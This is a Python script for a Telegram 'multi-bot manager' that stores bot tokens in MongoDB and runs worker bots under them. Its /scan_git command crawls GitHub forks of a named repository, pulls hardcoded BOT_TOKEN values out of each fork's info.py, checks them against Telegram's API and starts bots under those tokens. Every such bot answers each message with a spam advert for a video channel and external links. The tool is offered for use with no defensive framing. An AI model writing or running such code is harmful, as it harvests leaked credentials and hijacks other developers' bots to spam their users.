"""Telegram Multi-Bot Manager with MongoDB storage.

This script starts a *master bot* plus one worker bot per token stored in a
MongoDB collection.  The master bot offers simple admin commands to manage the
worker-bot tokens at runtime:

  /addtoken <TOKEN …> – Add one or multiple worker bot tokens and immediately start them.
  /stats              – Count all worker bot tokens that are currently stored and live.
  /scan_git <OWNER> <REPO> <RANGE> – Scan GitHub forks for BOT_TOKEN occurrences and add valid ones.
  /help               – Show the command help.
  /start              – Start master bot.

Before starting, create the following environment variables (or hard-code them
below if you prefer):

  MASTER_BOT_TOKEN  – The Telegram token of your admin/master bot
  ADMIN_IDS         – Comma-separated list of Telegram user IDs that are allowed to use admin commands.
  MONGODB_URI       – A MongoDB connection string, e.g.:
                      "mongodb://localhost:27017" or a full Atlas URI


The script stores tokens in database "telegram_bots" collection "bot_tokens".
Each document has the form {"token": "<bot token string>"}.

Requirements (see requirements.txt):
  python-telegram-bot==13.15  # long-term-support branch for PTB v13
  pymongo>=3.14               # MongoDB client
  standard-imghdr>=0.0.2      # shim for imghdr module removed in Py 3.13
"""
from __future__ import annotations

import logging
import asyncio
import re
import httpx
import os
import threading
from typing import List

# Third-party imports – make sure dependencies are installed.
try:
    from telegram import Update
    from telegram.ext import (
        Updater,
        MessageHandler,
        Filters,
        CallbackContext,
        CommandHandler,
    )
except ImportError as exc:
    raise SystemExit(
        "python-telegram-bot is not installed. Please run 'pip install -r requirements.txt' first."
    ) from exc

try:
    from pymongo import MongoClient, errors as mongo_errors
except ImportError as exc:
    raise SystemExit(
        "pymongo is not installed. Please run 'pip install -r requirements.txt' first."
    ) from exc

try:
    from dotenv import load_dotenv  # new
    load_dotenv()  # new
except ImportError:
    # dotenv is optional; continue if not present
    pass

# ---------------------------------------------------------------------------
# Config ----------------------------------------------------------------------

from config import (
    DB_NAME as _DB_NAME,
    COLL_NAME as _COLL_NAME,
    REQUEST_KWARGS as _REQ_KWARGS,
    MONGODB_URI as _ENV_MONGO,
    MASTER_BOT_TOKEN as _ENV_MASTER,
    ADMIN_IDS as _ADMINS,
)

text = '''
🎥 Join X Video – Get Direct Video Files Instantly! 🎥

📁 In this channel, we share:
✅ Full videos in high quality
✅ Direct downloadable files
✅ Fast updates – straight to your Telegram!

🚀 Don't miss out on the latest content delivered directly to you.

Join now: @Bossjee_bot

https://electric-vinni-xyzgetmodp-8bec2832.koyeb.app
https://electric-vinni-xyzgetmodp-8bec2832.koyeb.app
'''

# ---------------------------------------------------------------------------
# Mongo helpers ----------------------------------------------------------------


def get_mongo_collection(uri: str):
    client = MongoClient(uri)
    db = client[_DB_NAME]
    return db[_COLL_NAME]


def fetch_tokens(coll) -> List[str]:
    """Return all bot tokens stored in MongoDB."""
    return [doc["token"] for doc in coll.find({}, {"_id": 0, "token": 1})]


def store_token(coll, token: str) -> None:
    """Insert a token if it does not yet exist."""
    try:
        coll.update_one({"token": token}, {"$setOnInsert": {"token": token}}, upsert=True)
    except mongo_errors.PyMongoError as exc:
        logging.exception("Failed to store token: %s", exc)
        raise


# ---------------------------------------------------------------------------
# Worker bot helpers ----------------------------------------------------------


def create_worker_bot(token: str):
    """Create, start and return a worker bot Updater."""

    updater = Updater(
        token=token,
        use_context=True,
        request_kwargs=_REQ_KWARGS,
    )
    dispatcher = updater.dispatcher

    def on_message(update: Update, context: CallbackContext):  # noqa: ANN001
        chat_id = update.effective_chat.id
        context.bot.send_message(chat_id=chat_id, text=text)

    dispatcher.add_handler(MessageHandler(Filters.all, on_message))
    updater.start_polling()
    logging.info("Worker bot started for token %s…", token[:10])
    return updater


# Keep track of running worker Updater objects so we can add new ones at runtime.
_running_workers: dict[str, Updater] = {}
_running_lock = threading.Lock()


# ---------------------------------------------------------------------------
# Utility --------------------------------------------------------------------

def _is_admin(user_id: int) -> bool:
    """Return True if no admin list configured or user_id is in ADMIN_IDS."""
    return not _ADMINS or user_id in _ADMINS


# ---------------------------------------------------------------------------
# Master bot command handlers -------------------------------------------------


def cmd_addtoken(update: Update, context: CallbackContext):  # noqa: ANN001
    if not _is_admin(update.effective_user.id):
        update.message.reply_text("You are not authorised to use this command.")
        return

    if not context.args:
        update.message.reply_text("Usage: /addtoken <BOT_TOKEN> [<BOT_TOKEN2> …]")
        return

    coll = context.bot_data["coll"]  # type: ignore[index]

    added: list[str] = []
    for token in context.args:
        token = token.strip()
        if not token:
            continue
        # Store in DB first.
        try:
            store_token(coll, token)
        except Exception as exc:  # pragma: no cover
            update.message.reply_text(f"Failed to store token: {exc}")
            continue

        # Start new worker bot if not already running.
        with _running_lock:
            if token in _running_workers:
                continue
            try:
                worker_updater = create_worker_bot(token)
                _running_workers[token] = worker_updater
                added.append(token)
            except Exception as exc:  # pragma: no cover
                update.message.reply_text(f"Failed to start worker bot: {exc}")

    if added:
        update.message.reply_text(f"Started {len(added)} worker bot(s) ✅")
    else:
        update.message.reply_text("No new worker bots started (maybe they were already running).")


def cmd_listtokens(update: Update, context: CallbackContext):  # noqa: ANN001
    coll = context.bot_data["coll"]  # type: ignore[index]
    tokens = fetch_tokens(coll)
    if not tokens:
        update.message.reply_text("No tokens stored.")
    else:
        masked = [t[:5] + "…" + t[-5:] for t in tokens]
        update.message.reply_text("Stored tokens (masked):\n" + "\n".join(masked))


def cmd_stats(update: Update, context: CallbackContext):  # noqa: ANN001
    if not _is_admin(update.effective_user.id):
        update.message.reply_text("You are not authorised to use this command.")
        return
    coll = context.bot_data["coll"]  # type: ignore[index]
    total = coll.count_documents({})
    live = len(_running_workers)
    update.message.reply_text(f"Stored tokens: {total}\nRunning worker bots: {live}")


def cmd_help(update: Update, _context: CallbackContext):  # noqa: ANN001
    update.message.reply_text(
        "Available commands:\n"
        "/addtoken <TOKEN …> – Add one or multiple worker bot tokens and start them.\n"
        "/listtokens          – List stored bot tokens.\n"
        "/stats               – Show token and worker-bot counts.\n"
        "/scan_git <owner> <repo> <range> – Scan GitHub forks for BOT_TOKENs.\n"
        "/help                – Show this help message.\n"
    )


def cmd_start(update: Update, context: CallbackContext):  # noqa: ANN001
    cmd_help(update, context)


# ---------------------------------------------------------------------------
# Main -----------------------------------------------------------------------


def main() -> None:
    logging.basicConfig(
        format="%(asctime)s [%(levelname)s] %(name)s: %(message)s",
        level=logging.INFO,
    )

    mongo_uri = _ENV_MONGO
    master_token = _ENV_MASTER

    if not mongo_uri or not master_token:
        raise SystemExit(
            "Please set the environment variables MONGODB_URI and MASTER_BOT_TOKEN before running."
        )

    # Connect to MongoDB collection.
    coll = get_mongo_collection(mongo_uri)
    logging.info("Connected to MongoDB %s/%s", _DB_NAME, _COLL_NAME)

    # Start existing worker bots.
    for tok in fetch_tokens(coll):
        try:
            _running_workers[tok] = create_worker_bot(tok)
        except Exception:  # pragma: no cover
            logging.exception("Failed to start worker bot for token %s", tok)

    # ----------------------------------------------------------------------------
    # Start master/admin bot ------------------------------------------------------
    master_updater = Updater(token=master_token, use_context=True)
    disp = master_updater.dispatcher

    # Provide Mongo collection via bot_data so handlers can access it.
    disp.bot_data["coll"] = coll  # type: ignore[index]

    disp.add_handler(CommandHandler("addtoken", cmd_addtoken))
    disp.add_handler(CommandHandler("listtokens", cmd_listtokens))
    disp.add_handler(CommandHandler("stats", cmd_stats))
    disp.add_handler(CommandHandler("help", cmd_help))
    disp.add_handler(CommandHandler("start", cmd_start))
    disp.add_handler(CommandHandler("scan_git", cmd_scan_git))

    # Ensure webhook is deleted before starting polling
    from utils.webhook import ensure_webhook_deleted
    ensure_webhook_deleted(master_updater.bot)
    
    master_updater.start_polling()
    logging.info("Master bot started. Send /help to it for commands.")

    master_updater.idle()


# ---------------------------------------------------------------------------
# GitHub scanning helpers -----------------------------------------------------

GITHUB_API_URL = "https://api.github.com/repos/{owner}/{repo}/forks"

_pattern_bot_token = re.compile(r"BOT_TOKEN\s*=\s*environ\.get\('BOT_TOKEN',\s*[\"']([^\"']+)[\"']\)")

def _convert_to_raw(url: str) -> str:
    return url.replace("github.com", "raw.githubusercontent.com").replace("/blob/", "/")

async def _is_valid_bot(bot_token: str) -> bool:
    url = f"https://api.telegram.org/bot{bot_token}/getMe"
    try:
        async with httpx.AsyncClient() as client:
            resp = await client.get(url, timeout=5)
            data = resp.json()
            return data.get("ok", False)
    except Exception:
        return False

async def _fetch_forks(client: httpx.AsyncClient, owner: str, repo: str, page: int):
    url = f"{GITHUB_API_URL.format(owner=owner, repo=repo)}?page={page}&per_page=100"
    try:
        resp = await client.get(url, headers={"Accept": "application/vnd.github.v3+json"}, timeout=10)
        if resp.status_code != 200:
            return []
        return resp.json()
    except Exception:
        return []

async def _list_profile_paths(owner: str, repo: str, min_page: int, max_page: int):
    async with httpx.AsyncClient() as client:
        tasks = [_fetch_forks(client, owner, repo, p) for p in range(min_page, max_page + 1)]
        pages = await asyncio.gather(*tasks)
    forks = [item for sub in pages for item in sub]
    return [f"https://github.com/{f['owner']['login']}/{f['name']}/blob/Tech_VJ/info.py" for f in forks]

async def _scan_and_store(owner: str, repo: str, min_page: int, max_page: int, coll, bot, admin_chat_id):
    links = await _list_profile_paths(owner, repo, min_page, max_page)
    if not links:
        bot.send_message(chat_id=admin_chat_id, text="❌ No forks found.")
        return
    saved = 0
    async with httpx.AsyncClient() as client:
        for url in links:
            raw_url = _convert_to_raw(url)
            try:
                resp = await client.get(raw_url, timeout=5)
                if resp.status_code != 200:
                    continue
                m = _pattern_bot_token.search(resp.text)
                if not m:
                    continue
                token = m.group(1)
                if not await _is_valid_bot(token):
                    continue
                try:
                    store_token(coll, token)
                except Exception:
                    pass  # already stored or failure
                with _running_lock:
                    if token not in _running_workers:
                        try:
                            _running_workers[token] = create_worker_bot(token)
                        except Exception:
                            pass
                saved += 1
            except Exception:
                continue
    bot.send_message(chat_id=admin_chat_id, text=f"✅ Scan finished. Added/validated {saved} bot token(s).")

# ---------------------------------------------------------------------------
# New command: /scan_git ------------------------------------------------------

def cmd_scan_git(update: Update, context: CallbackContext):  # noqa: ANN001
    if not _is_admin(update.effective_user.id):
        update.message.reply_text("You are not authorised to use this command.")
        return
    if len(context.args) < 3:
        update.message.reply_text("Usage: /scan_git <REPO_OWNER> <REPO_NAME> <PAGE_RANGE>\nPAGE_RANGE examples: 1-30 or 1 30")
        return
    owner = context.args[0]
    repo = context.args[1]
    range_arg = context.args[2]
    if '-' in range_arg:
        parts = range_arg.split('-', 1)
        try:
            start, end = int(parts[0]), int(parts[1])
        except ValueError:
            update.message.reply_text("Invalid page range.")
            return
    elif len(context.args) >= 4:
        try:
            start, end = int(range_arg), int(context.args[3])
        except ValueError:
            update.message.reply_text("Invalid page range.")
            return
    else:
        update.message.reply_text("Invalid page range.")
        return
    update.message.reply_text(f"⏳ Starting GitHub scan for {owner}/{repo} pages {start}-{end}…")

    coll = context.bot_data["coll"]  # type: ignore[index]
    bot = context.bot
    chat_id = update.effective_chat.id

    # Run scan in background thread to avoid blocking handler thread
    def _run():
        asyncio.run(_scan_and_store(owner, repo, start, end, coll, bot, chat_id))
    threading.Thread(target=_run, daemon=True).start()


if __name__ == "__main__":
    main()